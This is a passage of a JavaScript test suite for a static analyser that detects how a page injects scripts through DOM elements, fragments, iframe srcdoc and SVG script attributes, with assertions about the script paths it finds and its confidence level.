      document.head.appendChild(script);
    `);
    assert.deepEqual(report.input.externalScripts, [], change);
    assert.equal(report.input.unresolvedDOMInlineScripts, true, change);
    assert.equal(report.verdict.confidence, 'medium', change);
  }
});

test('DOM inline layers recover after removing unknown Text and moving a node back to the script', () => {
  const report = analyze(`
    const script = document.createElement('script');
    const unknown = document.createTextNode(runtimeText);
    const known = document.createTextNode("import('./current.js')");
    const fragment = document.createDocumentFragment();
    script.appendChild(unknown);
    script.replaceChild(known, unknown);
    fragment.appendChild(known);
    script.appendChild(known);
    document.head.appendChild(script);
  `);
  assert.deepEqual(report.input.externalScripts, ['./current.js']);
  assert.equal(report.input.unresolvedDOMInlineScripts, undefined);
});

test('DOM inline text replacement clears stale text and preserves type and src precedence', () => {
  const report = analyze(`
    const cleared = document.createElement('script');
    cleared.text = "import('./stale.js')";
    cleared.replaceChildren();
    cleared.append();
    document.head.append(cleared);

    const reset = document.createElement('script');
    reset.append(runtimeText);
    reset.text = "import('./reset.js')";
    document.head.append(reset);

    const external = document.createElement('script');
    external.src = '';
    external.append(runtimeText);
    document.head.append(external);

    const inert = document.createElement('script');
    inert.type = 'application/json';
    inert.prepend(runtimeText);
    document.head.append(inert);

    const detached = document.createElement('script');
    detached.replaceChildren(runtimeText);
  `);
  assert.deepEqual(report.input.externalScripts, ['./reset.js']);
  assert.equal(report.deobfuscated.layers.length, 1);
  assert.equal(report.input.unresolvedDOMInlineScripts, undefined);
});

test('indeterminate DOM inline text operations suppress stale layers', () => {
  for (const change of [
    'script.append(runtimeText)',
    'script.prepend(...runtimeParts)',
    'script.replaceChildren(runtimeNode)',
    'if (enabled) script.replaceChildren()',
  ]) {
    const report = analyze(`
      const script = document.createElement('script');
      script.text = "import('./stale.js')";
      ${change};
      document.head.append(script);
    `);
    assert.deepEqual(report.input.externalScripts, [], change);
    assert.equal(report.deobfuscated.layers.length, 0, change);
    assert.equal(report.input.unresolvedDOMInlineScripts, true, change);
    assert.equal(report.verdict.confidence, 'medium', change);
  }
});

test('oversized DOM inline text assembly signals partial coverage', () => {
  const report = analyze(`
    const padding = ' '.repeat(400000);
    const oversized = document.createElement('script');
    oversized.append(padding, padding, padding, "import('./oversized.js')");
    document.head.append(oversized);
    const small = document.createElement('script');
    small.append("import('./small.js')");
    document.head.append(small);
  `);
  assert.deepEqual(report.input.externalScripts, ['./small.js']);
  assert.equal(report.input.unresolvedDOMInlineScripts, true);
});

test('indeterminate DOM inline text leaves the string evaluation budget for later scripts', () => {
  const largeParts = Array.from({ length: 100 }, (_, index) => `' '.repeat(${400000 + index})`).join(', ');
  const report = analyze(`
    const noisy = document.createElement('script');
    noisy.append(runtimeText, ${largeParts});
    document.head.append(noisy);
    const next = document.createElement('script');
    next.append((() => "import('./next.js')")());
    document.head.append(next);
  `);
  assert.deepEqual(report.input.externalScripts, ['./next.js']);
  assert.equal(report.input.unresolvedDOMInlineScripts, true);
});

test('DOM inline layers use classic script grammar and stay distinct from other layers', () => {
  const body = "import './module-only.js';";
  const dom = `const script = document.createElement('script'); script.text = ${JSON.stringify(body)}; document.head.append(script);`;
  const classic = analyze(dom);
  assert.deepEqual(classic.input.externalScripts, []);
  assert.equal(classic.deobfuscated.layers.length, 1);
  assert.equal(classic.verdict.confidence, 'medium');

  const mixed = analyze(`${dom} eval(${JSON.stringify(body)});`);
  assert.deepEqual(mixed.input.externalScripts, ['./module-only.js']);
  assert.equal(mixed.deobfuscated.layers.length, 2);
});

test('DOM inline modules analyze imports, reexports and top-level await from the effective text', () => {
  const code = "import './dep.js'; export * from './reexport.js'; await import('./lazy.js'); import(new URL('./relative.js', import.meta.url));";
  const report = analyze(`
    const script = document.createElement('script');
    script.text = "import('./old.js')";
    script.setAttribute('type', 'MoDuLe');
    script.textContent = ${JSON.stringify(code)};
    document.head.append(script);
    script.type = 'application/json';
    script.text = "import('./late.js')";
    const second = document.createElement('script');
    second.type = 'module';
    second.text = ${JSON.stringify(code)};
    document.head.append(second);
  `);
  assert.deepEqual(report.input.externalScripts, ['./dep.js', './reexport.js', './lazy.js', './relative.js']);
  assert.equal(report.input.unresolvedDOMInlineScripts, undefined);
  assert.equal(report.deobfuscated.layers.length, 1);
  assert.deepEqual(report.deobfuscated.layers[0].origins.map(({ via }) => via), ['script.textContent', 'script.text']);
});

test('DOM inline module text stays separate from classic and permissive layers', () => {
  const body = JSON.stringify("import('./same.js');");
  const report = analyze(`
    const classic = document.createElement('script'); classic.text = ${body}; document.head.append(classic);
    const module = document.createElement('script'); module.type = 'module'; module.text = ${body}; document.head.append(module);
    eval(${body});
  `);
  assert.deepEqual(report.input.externalScripts, ['./same.js']);
  assert.equal(report.deobfuscated.layers.length, 3);
  assert.ok(report.deobfuscated.layers.every(({ origins }) => origins.length === 1));
});

test('DOM inline modules reject classic-only or permissive syntax', () => {
  for (const body of ["with ({}) { import('./classic-only.js'); }", "return import('./lax-only.js');"]) {
    const report = analyze(`
      const script = document.createElement('script');
      script.type = 'module'; script.text = ${JSON.stringify(body)}; document.head.append(script);
    `);
    assert.deepEqual(report.input.externalScripts, [], body);
    assert.equal(report.deobfuscated.layers.length, 1, body);
    assert.equal(report.verdict.confidence, 'medium', body);
  }
});

test('DOM inline module coverage respects effective type and src precedence', () => {
  const report = analyze(`
    const blocked = document.createElement('script');
    blocked.type = 'module'; blocked.text = runtimeCode; blocked.src = ''; document.head.append(blocked);
    const inert = document.createElement('script');
    inert.type = ' module '; inert.text = runtimeCode; document.head.append(inert);
    const enabled = document.createElement('script');
    enabled.type = 'application/json'; enabled.src = '';
    enabled.text = "export * from './enabled.js'";
    enabled.removeAttribute('src'); enabled.type = 'module'; document.head.append(enabled);
  `);
  assert.deepEqual(report.input.externalScripts, ['./enabled.js']);
  assert.equal(report.input.unresolvedDOMInlineScripts, undefined);
  assert.equal(report.deobfuscated.layers.length, 1);
});

test('native document fragments use the effective script and iframe state at connection', () => {
  const report = analyze(`
    const fragment = document.createDocumentFragment();
    const alias = fragment;
    const external = document.createElement('script');
    external.src = './old.js';
    alias.appendChild(external);
    external.src = './current.js';
    const inline = document.createElement('script');
    inline.type = 'application/json';
    inline.text = "import('./old-inline.js')";
    alias.append(document.createElement('div'), inline);
    inline.type = 'module';
    inline.textContent = "export * from './inline.js'";
    const frame = document.createElement('iframe');
    frame.srcdoc = '<script src="./old-frame.js"></script>';
    alias.prepend(frame);
    frame.srcdoc = '<script src="./frame.js"></script>';
    document.head.appendChild(alias);
  `);
  assert.deepEqual(report.input.externalScripts, ['./current.js', './frame.js', './inline.js']);
  assert.equal(report.deobfuscated.layers.length, 1);
  assert.equal(report.input.unresolvedDOMInlineScripts, undefined);
});

test('fragment transfer respects direct removals, detached fragments and reuse after transfer', () => {
  const report = analyze(`
    const fragment = document.createDocumentFragment();
    const removed = document.createElement('script');
    removed.src = './removed.js';
    fragment.appendChild(removed);
    fragment.removeChild(removed);
    const cleared = document.createElement('script');
    cleared.text = "import('./cleared.js')";
    fragment.append(cleared);
    fragment.replaceChildren();
    const first = document.createElement('script');
    first.text = "import('./first.js')";
    fragment.append(first);
    document.body.append(fragment);
    first.text = "import('./later.js')";
    document.body.append(fragment);
    const second = document.createElement('script');
    second.src = './second.js';
    fragment.append(second);
    document.body.append(fragment);
    const detached = document.createDocumentFragment();
    removed.src = './detached.js';
    detached.append(removed);
  `);
  assert.deepEqual(report.input.externalScripts, ['./second.js', './first.js']);
  assert.equal(report.deobfuscated.layers.length, 1);
});

test('positional fragment mutations use the remaining direct children and their state at connection', () => {
  const report = analyze(`
    const fragment = document.createDocumentFragment();
    const other = document.createDocumentFragment();
    const anchor = document.createElement('div');
    const reference = anchor;
    const external = document.createElement('script');
    external.src = './old-external.js';
    const replaced = document.createElement('script');
    replaced.src = './replaced.js';
    const inline = document.createElement('script');
    inline.text = "import('./old-inline.js')";
    const frame = document.createElement('iframe');
    frame.srcdoc = '<script src="./old-frame.js"></script>';

    fragment.insertBefore(external, null);
    fragment.append(anchor, replaced);
    fragment.insertBefore(inline, reference);
    other.append(frame);
    fragment.replaceChild(frame, replaced);
    fragment.replaceChild(inline, inline);
    document.head.append(other);
    external.src = './external.js';
    inline.type = 'module';
    inline.textContent = "export * from './inline.js'";
    frame.srcdoc = '<script src="./frame.js"></script>';
    document.head.append(fragment);
  `);
  assert.deepEqual(report.input.externalScripts, ['./external.js', './frame.js', './inline.js']);
  assert.equal(report.deobfuscated.layers.length, 1);
  assert.equal(report.verdict.confidence, 'medium');
});

test('positional fragment mutations cannot connect a script through an invalid reference', () => {
  for (const [setup, operation] of [
    ['', 'fragment.insertBefore(script)'],
    ['', 'fragment.replaceChild(script, null)'],
    ['other.append(reference);', 'fragment.insertBefore(script, reference)'],
    ['fragment.append(reference); reference.remove();', 'fragment.replaceChild(script, reference)'],
    ['fragment.append(reference); other.append(reference);', 'fragment.replaceChild(script, reference)'],
    ['fragment.append(reference); document.body.append(reference);', 'fragment.insertBefore(script, reference)'],
    ['parent.append(reference); fragment.append(parent);', 'fragment.insertBefore(script, reference)'],
  ]) {
    const report = analyze(`
      const fragment = document.createDocumentFragment();
      const other = document.createDocumentFragment();
      const parent = document.createElement('div');
      const reference = document.createElement('span');
      const script = document.createElement('script');
      script.src = './invalid.js';
      ${setup}
      ${operation};
      document.head.append(fragment);
    `);
    assert.deepEqual(report.input.externalScripts, [], operation);
  }
});

test('native fragments preserve active children among Text and Comment siblings and references', () => {
  const report = analyze(`
    const fragment = document.createDocumentFragment();
    const marker = document.createTextNode(runtimeLabel);
    const note = document.createComment('<script src="./comment.js"></script>');
    const outgoing = document.createElement('script');
    outgoing.src = './outgoing.js';
    const script = document.createElement('script');
    script.src = './current.js';
    const frame = document.createElement('iframe');
    frame.srcdoc = '<script src="./frame.js"></script>';
    fragment.appendChild(marker);
    fragment.append(outgoing, note, frame);
    fragment.insertBefore(script, marker);
    fragment.replaceChild(marker, outgoing);
    fragment.removeChild(note);
    { consume(marker); }
    document.head.appendChild(fragment);
  `);
  assert.deepEqual(report.input.externalScripts, ['./current.js', './frame.js']);
  assert.equal(report.input.unresolvedDOMInlineScripts, undefined);
});

test('an opaque use of an ordinary fragment child preserves unrelated script coverage', () => {
  const report = analyze(`
    const fragment = document.createDocumentFragment();
    const reference = document.createElement('div');
    const script = document.createElement('script');
    script.src = './connected.js';
    fragment.append(reference, script);
    document.body.contains(reference);
    document.head.append(fragment);
  `);
  assert.deepEqual(report.input.externalScripts, ['./connected.js']);
});

test('fragment coverage requires a native fragment and same-block direct children and connection', () => {
  const report = analyze(`
    function shadow(document) {
      const fragment = document.createDocumentFragment();
      const script = window.document.createElement('script');
      script.src = './shadowed.js';
      fragment.append(script);
      window.document.body.append(fragment);
    }
    const fragment = document.createDocumentFragment();
    const script = document.createElement('script');
    script.src = './different-block.js';
    if (enabled) { fragment.append(script); }
    document.body.append(fragment);
    const host = document.createDocumentFragment();
    const iframe = document.createElement('iframe');
    iframe.srcdoc = runtimeMarkup;
    host.append(iframe);
    document.body.insertAdjacentElement('beforeend', host);
    const escaped = document.createDocumentFragment();
    const other = document.createElement('script');
    other.src = './escaped.js';
    escaped.append(other);
    let alias = escaped;
    alias.replaceChildren();
    alias = null;
    document.body.append(escaped);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedIframeSrcdoc, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('fragment coverage discards unproven contents after indirect or out-of-block access', () => {
  for (const [prefix, before, after] of [
    ['', 'const holder = { fragment }; holder.fragment.replaceChildren();', ''],
    ['', 'const holder = [fragment]; holder[0].replaceChildren();', ''],
    ['', 'const holder = [...[fragment]]; holder[0].replaceChildren();', ''],
    ['', 'clear();', 'function clear() { fragment.replaceChildren(); }'],
    ['function clear() { fragment.replaceChildren(); }', 'clear();', ''],
    ['function detach() { script.remove(); }', 'detach();', ''],
    ['', 'detach();', 'function detach() { script.remove(); }'],
    ['', 'detach();', "function detach() { document.createElement('div').append(script); }"],
    ['', 'fragment.textContent++;', ''],
  ]) {
    const report = analyze(`
      ${prefix}
      const fragment = document.createDocumentFragment();
      const script = document.createElement('script');
      script.src = './unused.js';
      fragment.append(script);
      ${before}
      document.head.append(fragment);
      ${after}
    `);
    assert.deepEqual(report.input.externalScripts, [], before);
  }
});

test('an unproven fragment transfer preserves earlier candidate sources at a later direct insertion', () => {
  const report = analyze(`
    const fragment = document.createDocumentFragment();
    const script = document.createElement('script');
    script.src = './first.js';
    fragment.append(script);
    document.head.append(fragment);
    script.src = './second.js';
    document.head.append(script);
    function clear() { fragment.replaceChildren(); }
  `);
  assert.deepEqual(report.input.externalScripts, ['./first.js', './second.js']);
});

test('inserted iframes contribute external scripts from static srcdoc writes', () => {
  const report = analyze(`
    const frame = document.createElement('iframe');
    frame.srcdoc = '<script src="./one.js"></script>';
    document.body.append(frame);

    const other = window.document.createElement('IFRAME');
    const alias = other;
    const folder = './';
    alias.setAttribute('src' + 'doc', '<script type="module" src="' + folder + 'two.js"></script>');
    document.body.appendChild(other);

    const late = document.createElement('iframe');
    document.body.prepend(late);
    late.srcdoc = '<script src="./one.js"></script><script src="./late.js"></script>';
  `);
  assert.deepEqual(report.input.externalScripts, ['./one.js', './two.js', './late.js']);
  assert.equal(report.verdict.confidence, 'medium');
  assert.match(report.verdict.reasons.join(), /External script contents were not analyzed/);
});

test('iframe srcdoc coverage keeps writes that can apply at insertion', () => {
  const report = analyze(`
    const frame = document.createElement('iframe');
    frame.srcdoc = '<script src="./superseded.js"></script>';
    frame.setAttribute('srcdoc', '<script src="./current.js"></script>');
    document.body.append(frame);
    frame.srcdoc = '<script src="./later.js"></script>';

    const unknown = document.createElement('iframe');
    unknown.srcdoc = '<script src="./superseded-by-runtime.js"></script>';
    unknown.srcdoc = runtimeMarkup;
    document.body.append(unknown);

    const removed = document.createElement('iframe');
    removed.srcdoc = '<script src="./removed.js"></script>';
    removed.removeAttribute('srcdoc');
    document.body.append(removed);
  `);
  assert.deepEqual(report.input.externalScripts, ['./current.js', './later.js']);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.input.unresolvedIframeSrcdoc, true);
});

test('iframe srcdoc coverage tracks namespace-specific writes and removals with null or empty namespace', () => {
  for (const namespace of ['null', "''"]) {
    const report = analyze(`
      const written = document.createElement('iframe');
      written.srcdoc = runtimeMarkup;
      written.setAttributeNS(${namespace}, 'srcdoc', '<script src="./current.js"></script>');
      written.removeAttributeNS('urn:example', 'srcdoc');
      document.body.append(written);

      const removed = document.createElement('iframe');
      removed.srcdoc = '<script src="./removed.js"></script>';
      removed.setAttributeNS('urn:example', 'srcdoc', runtimeMarkup);
      removed.removeAttributeNS(${namespace}, 'srcdoc');
      document.body.append(removed);

      const foreign = document.createElement('iframe');
      foreign.setAttributeNS('urn:example', 'srcdoc', '<script src="./foreign.js"></script>');
      document.body.append(foreign);
    `);
    assert.deepEqual(report.input.externalScripts, ['./current.js']);
    assert.equal(report.input.unresolvedIframeSrcdoc, undefined);
  }
});

test('iframe srcdoc coverage respects false toggles and proven overwrites before insertion', () => {
  const report = analyze(`
    const removed = document.createElement('iframe');
    removed.srcdoc = '<script src="./removed.js"></script>';
    removed.toggleAttribute('SRCDOC', false);
    document.body.append(removed);

    const removedUnknown = document.createElement('iframe');
    removedUnknown.setAttribute('srcdoc', runtimeMarkup);
    removedUnknown.toggleAttribute('srcdoc', false);
    document.body.append(removedUnknown);

    const overwritten = document.createElement('iframe');
    overwritten.srcdoc = runtimeMarkup;
    overwritten.srcdoc = '<p>Preview</p>';
    document.body.append(overwritten);

    const scalar = document.createElement('iframe');
    scalar.srcdoc = false;
    document.body.append(scalar);

    const detached = document.createElement('iframe');
    detached.srcdoc = runtimeMarkup;
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedIframeSrcdoc, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('iframe srcdoc coverage retains HTML that may apply before a removal', () => {
  const report = analyze(`
    const passed = document.createElement('iframe');
    passed.srcdoc = runtimeMarkup;
    mount(passed);
    passed.removeAttributeNS(null, 'srcdoc');
    document.body.append(passed);

    const competing = document.createElement('iframe');
    competing.setAttributeNS('urn:example', 'srcdoc', 'other namespace');
    competing.srcdoc = '<script src="./possible.js"></script>';
    competing.toggleAttribute('srcdoc', false);
    document.body.append(competing);
  `);
  assert.deepEqual(report.input.externalScripts, ['./possible.js']);
  assert.equal(report.input.unresolvedIframeSrcdoc, true);
});

test('iframe srcdoc coverage concatenates known markup before and after insertion', () => {
  const report = analyze(`
    const frame = document.createElement('iframe');
    frame.setAttributeNS(null, 'srcdoc', '<script src="./');
    frame.setAttributeNS('urn:example', 'srcdoc', 'foreign attribute');
    frame.toggleAttribute('srcdoc', true);
    frame.srcdoc += 'assembled.js"></script>';
    document.body.append(frame);
    frame.srcdoc += '<script src="./later.js"></script>';
    inspect(frame);

    const cleared = document.createElement('iframe');
    cleared.srcdoc = '<script src="./removed.js"></script>';
    cleared.removeAttribute('srcdoc');
    cleared.srcdoc += '<script src="./fresh.js"></script>';
    document.body.append(cleared);
  `);
  assert.deepEqual(report.input.externalScripts, ['./assembled.js', './later.js', './fresh.js']);
  assert.equal(report.input.unresolvedIframeSrcdoc, undefined);
  assert.equal(report.verdict.confidence, 'medium');
});

test('iframe srcdoc compound coverage respects logical short-circuiting', () => {
  const report = analyze(`
    const empty = document.createElement('iframe');
    empty.srcdoc &&= runtimeMarkup;
    empty.srcdoc ??= '<script src="./nullish.js"></script>';
    empty.srcdoc ||= '<script src="./default.js"></script>';
    empty.srcdoc ||= runtimeMarkup;
    document.body.append(empty);

    const filled = document.createElement('iframe');
    filled.srcdoc = '<script src="./old.js"></script>';
    filled.srcdoc &&= '<script src="./current.js"></script>';
    filled.srcdoc ??= runtimeMarkup;
    document.body.append(filled);

    const initiallyUnknown = document.createElement('iframe');
    initiallyUnknown.srcdoc = runtimeMarkup;
    initiallyUnknown.srcdoc &&= '<script src="./conditional.js"></script>';
    initiallyUnknown.srcdoc ||= '<script src="./if-empty.js"></script>';
    initiallyUnknown.srcdoc += '';
    document.body.append(initiallyUnknown);
  `);
  assert.deepEqual(report.input.externalScripts, ['./default.js', './current.js', './conditional.js', './if-empty.js']);
  assert.equal(report.input.unresolvedIframeSrcdoc, undefined);
});

test('iframe srcdoc compound coverage preserves candidate markup when the prior value is uncertain', () => {
  const report = analyze(`
    const frame = document.createElement('iframe');
    frame.srcdoc = '<script src="./possible.js"></script>';
    configure(frame);
    frame.srcdoc ||= '<script src="./fallback.js"></script>';
    document.body.append(frame);

    const overwritten = document.createElement('iframe');
    overwritten.srcdoc += runtimeMarkup;
    overwritten.srcdoc = '<script src="./known.js"></script>';
    document.body.append(overwritten);
  `);
  assert.deepEqual(report.input.externalScripts, ['./possible.js', './fallback.js', './known.js']);
  assert.equal(report.input.unresolvedIframeSrcdoc, true);
  const replaced = analyze(`
    const frame = document.createElement('iframe');
    frame.srcdoc += runtimeMarkup;
    frame.removeAttributeNS(null, 'srcdoc');
    document.body.append(frame);
  `);
  assert.equal(replaced.input.unresolvedIframeSrcdoc, undefined);
  assert.equal(replaced.verdict.confidence, 'high');
});

test('iframe srcdoc coverage requires a real iframe and recognizable insertion', () => {
  const report = analyze(`
    const detached = document.createElement('iframe');
    detached.srcdoc = '<script src="./detached.js"></script>';
    const mockParent = { append() {} };
    mockParent.append(detached);

    function shadow(document) {
      const frame = document.createElement('iframe');
      frame.setAttribute('srcdoc', '<script src="./fake.js"></script>');
      globalThis.document.body.append(frame);
    }
    const div = document.createElement('div');
    div.srcdoc = '<script src="./div.js"></script>';
    document.body.append(div);

    const inert = document.createElement('iframe');
    inert.srcdoc = '<script type="application/json" src="./data.js"></script>';
    document.body.append(inert);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.verdict.confidence, 'high');
});

test('iframe srcdoc coverage preserves candidates when another namespace can absorb a write or removal', () => {
  const report = analyze(`
    const written = document.createElement('iframe');
    written.setAttributeNS('urn:example', 'srcdoc', 'other namespace');
    written.srcdoc = '<script src="./kept-after-write.js"></script>';
    written.setAttribute('srcdoc', '<script src="./possible-write.js"></script>');
    document.body.append(written);

    const removed = document.createElement('iframe');
    removed.setAttributeNS('urn:example', 'srcdoc', 'other namespace');
    removed.srcdoc = '<script src="./kept-after-removal.js"></script>';
    removed.removeAttribute('srcdoc');
    document.body.append(removed);
  `);
  assert.deepEqual(report.input.externalScripts, ['./kept-after-write.js', './possible-write.js', './kept-after-removal.js']);
});

test('scoped DOM lookups contribute script destinations through stable aliases and static indices', () => {
  for (const receiver of [
    "head.querySelector('meta')",
    "document.querySelector('head').querySelector('meta')",
    "head.querySelectorAll('meta')[0]",
    "head.getElementsByTagName('meta')[0]",
    "head.getElementsByClassName('anchor')[index]",
    'anchors[index]',
  ]) {
    const report = analyze(`
      const script = document.createElement('script');
      script.src = './widget.js';
      const head = document.head;
      const index = 1 - 1;
      const anchors = head.querySelectorAll('meta');
      ${receiver}.after(script);
    `);
    assert.deepEqual(report.input.externalScripts, ['./widget.js'], receiver);
    assert.equal(report.verdict.confidence, 'medium', receiver);
  }
});

test('scoped DOM lookups recognize iframe srcdoc and preserve source ordering', () => {
  const report = analyze(`
    const frame = document.createElement('iframe');
    frame.srcdoc = '<script src="./old.js"></script>';
    frame.srcdoc = '<script src="./frame.js"></script>';
    const main = document.body.querySelector('main');
    main.querySelectorAll('.target')[0].append(frame);
  `);
  assert.deepEqual(report.input.externalScripts, ['./frame.js']);
  assert.equal(report.verdict.confidence, 'medium');
});

test('scoped DOM lookups require document-backed roots and supported, bounded lookups', () => {
  const deepLookup = "document.head" + ".querySelector('div')".repeat(24);
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './unused.js';
    const detached = document.createElement('div');
    detached.querySelector('meta').after(script);
    function shadow(document) {
      document.head.querySelector('meta').after(script);
    }
    document.head.getElementById('anchor').after(script);
    document.head.querySelector().after(script);
    document.head.getElementsByTagName()[0].after(script);
    document.head.querySelectorAll('meta')[runtimeIndex].after(script);
    document.head.querySelectorAll('meta')['01'].after(script);
    ${deepLookup}.append(script);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.verdict.confidence, 'high');
});

test('DOM insertion coverage expands literal spreads in variadic calls', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './first.js';
    document.head.append(...[script]);
    script.src = './second.js';
    document.head.append(script);

    const extra = document.createElement('script');
    extra.src = './sibling.js';
    document.currentScript.after(' ', ...[...[], extra]);

    const frame = document.createElement('iframe');
    frame.srcdoc = '<script src="./frame.js"></script>';
    document.body.replaceChildren(...[frame]);

    const passed = document.createElement('script');
    passed.src = './possibly-loaded.js';
    mount(...[passed]);
    passed.src = './confirmed.js';
    document.head.append(passed);
  `);
  assert.deepEqual(report.input.externalScripts, [
    './first.js', './second.js', './sibling.js', './frame.js', './possibly-loaded.js', './confirmed.js',
  ]);
});

test('HTML createElementNS contributes script and iframe destinations and preserves source order', () => {
  const report = analyze(`
    const namespace = 'http://www.w3.org/1999/' + 'xhtml';
    const script = document['createElement' + 'NS'](namespace, 'script');
    script.src = './superseded.js';
    script.src = './current.js';
    document.head.append(script);

    let frame;
    frame = window.document.createElementNS(namespace, 'iframe');
    frame.srcdoc = '<script src="./superseded-frame.js"></script>';
    frame.setAttribute('srcdoc', '<script src="./frame.js"></script>');
    document.body.append(...[frame]);
  `);
  assert.deepEqual(report.input.externalScripts, ['./current.js', './frame.js']);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'medium');
});

test('createElementNS coverage requires supported namespaces, exact names and recognizable DOM identity', () => {
  const report = analyze(`
    const html = 'http://www.w3.org/1999/xhtml';
    const svg = document.createElementNS('http://www.w3.org/2000/svg', 'script');
    svg.src = './svg.js';
    document.head.append(svg);
    const unknown = document.createElementNS(runtimeNamespace, 'script');
    unknown.src = './unknown.js';
    document.head.append(unknown);
    const empty = document.createElementNS('', 'script');
    empty.src = './empty.js';
    document.head.append(empty);
    const upper = document.createElementNS(html, 'SCRIPT');
    upper.src = './upper.js';
    document.head.append(upper);
    const prefixed = document.createElementNS(html, 'h:iframe');
    prefixed.srcdoc = '<script src="./prefixed.js"></script>';
    document.body.append(prefixed);
    const detached = document.createElementNS(html, 'script');
    detached.src = './detached.js';
    function shadow(document) {
      const fake = document.createElementNS(html, 'iframe');
      fake.srcdoc = '<script src="./fake.js"></script>';
      globalThis.document.body.append(fake);
    }
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('SVG script coverage honors href precedence, overwrites and namespace-aware removal', () => {
  const report = analyze(`
    const svg = 'http://www.w3.org/2000/svg';
    const xlink = 'http://www.w3.org/1999/xlink';
    const root = document.querySelector('svg');

    const current = document.createElementNS(svg, 'script');
    current.setAttribute('href', './superseded.js');
    current.setAttributeNS(null, 'href', './current.js');
    current.setAttributeNS(xlink, 'xlink:href', './shadowed.js');
    root.append(current);

    const fallback = document.createElementNS(svg, 'script');
    fallback.setAttributeNS(xlink, 'xlink:href', './superseded-fallback.js');
    fallback.setAttributeNS(xlink, 'xlink:href', './fallback.js');
    fallback.setAttribute('href', './removed.js');
    fallback.removeAttribute('href');
    root.append(fallback);

    const empty = document.createElementNS(svg, 'script');
    empty.setAttribute('href', '');
    empty.setAttributeNS(xlink, 'xlink:href', './shadowed-by-empty.js');
    root.append(empty);

    const removed = document.createElementNS(svg, 'script');
    removed.setAttributeNS(xlink, 'xlink:href', './removed-xlink.js');
    removed.removeAttributeNS(xlink, 'href');
    root.append(removed);
  `);
  assert.deepEqual(report.input.externalScripts, ['./current.js', './fallback.js']);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'medium');
});

test('SVG script coverage requires an eligible element and a supported source attribute', () => {
  const report = analyze(`
    const svg = 'http://www.w3.org/2000/svg';
    const root = document.querySelector('svg');
    const script = document.createElementNS(svg, 'script');
    script.setAttribute('HREF', './upper-attr.js');
    script.setAttribute('xlink:href', './unnamespaced.js');
    script.setAttributeNS('urn:other', 'other:href', './other-attr.js');
    root.append(script);

    const html = document.createElement('script');
    html.setAttribute('href', './html.js');
    const custom = document.createElement('svg:script');
    custom.setAttribute('href', './custom.js');
    root.append(html, custom);

    const upper = document.createElementNS(svg, 'SCRIPT');
    upper.setAttribute('href', './upper-tag.js');
    root.append(upper);
    const prefixed = document.createElementNS(svg, 's:script');
    prefixed.setAttribute('href', './prefixed.js');
    root.append(prefixed);
    const detached = document.createElementNS(svg, 'script');
    detached.setAttribute('href', runtimePath);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('SVG script coverage distinguishes qualified-name mutations from namespace-specific ones', () => {
  const report = analyze(`
    const svg = 'http://www.w3.org/2000/svg';
    const xlink = 'http://www.w3.org/1999/xlink';
    const root = document.querySelector('svg');

    const current = document.createElementNS(svg, 'script');
    current.setAttributeNS(xlink, 'href', './shadowed.js');
    current.setAttributeNS(null, 'href', './primary.js');
    root.append(current);
    current.setAttributeNS(null, 'href', './later.js');

    const updated = document.createElementNS(svg, 'script');
    updated.setAttributeNS(xlink, 'legacy:href', './old.js');
    updated.setAttribute('legacy:href', './updated.js');
    root.append(updated);

    const removed = document.createElementNS(svg, 'script');
    removed.setAttributeNS(xlink, 'xlink:href', './removed.js');
    removed.removeAttribute('xlink:href');
    root.append(removed);

    const firstMatch = document.createElementNS(svg, 'script');
    firstMatch.setAttribute('xlink:href', './inert.js');
    firstMatch.setAttributeNS(xlink, 'xlink:href', './unchanged.js');
    firstMatch.setAttribute('xlink:href', './still-inert.js');
    root.append(firstMatch);
  `);
  assert.deepEqual(report.input.externalScripts, ['./primary.js', './later.js', './updated.js', './unchanged.js']);
});

test('SVG script coverage retains candidate destinations when attribute order is uncertain', () => {
  const report = analyze(`
    const script = document.createElementNS('http://www.w3.org/2000/svg', 'script');
    script.setAttributeNS('http://www.w3.org/1999/xlink', 'xlink:href', './fallback.js');
    script.setAttribute('href', './primary.js');
    script.removeAttribute(runtimeName);
    document.querySelector('svg').append(script);
  `);
  assert.deepEqual(report.input.externalScripts, ['./fallback.js', './primary.js']);
});

test('DOM collection item and namedItem lookups support chained script and iframe insertion', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './from-item.js';
    const nodes = document.body.querySelectorAll('section');
    nodes.item(1 + 1).getElementsByTagName('div').item(0).append(script);

    const frame = document.createElement('iframe');
    frame.srcdoc = '<script src="./from-named-item.js"></script>';
    const entries = document.getElementsByClassName('target');
    entries.namedItem('an' + 'chor').before(frame);
  `);
  assert.deepEqual(report.input.externalScripts, ['./from-item.js', './from-named-item.js']);
  assert.equal(report.verdict.confidence, 'medium');
});

test('DOM insertion coverage recognizes children and document.scripts as collections', () => {
  for (const receiver of [
    'children[0]', 'children.item(0)', "children.namedItem('anchor')",
    'scripts[0]', 'scripts.item(0)', "scripts.namedItem('anchor')",
  ]) {
    const report = analyze(`
      const script = document.createElement('script');
      script.src = './widget.js';
      const children = document.head.querySelector('div')['chil' + 'dren'];
      const doc = window.document;
      const scripts = doc.scripts;
      ${receiver}.after(script);
    `);
    assert.deepEqual(report.input.externalScripts, ['./widget.js'], receiver);
    assert.equal(report.verdict.confidence, 'medium', receiver);
  }
});

test('DOM insertion coverage follows first and last element children through chained lookups', () => {
  const report = analyze(`
    const script = document.createElement('script');
    script.src = './nested.js';
    const first = document.getElementById('anchor').firstElementChild;
    first.children.item(0).lastElementChild.append(script);
  `);
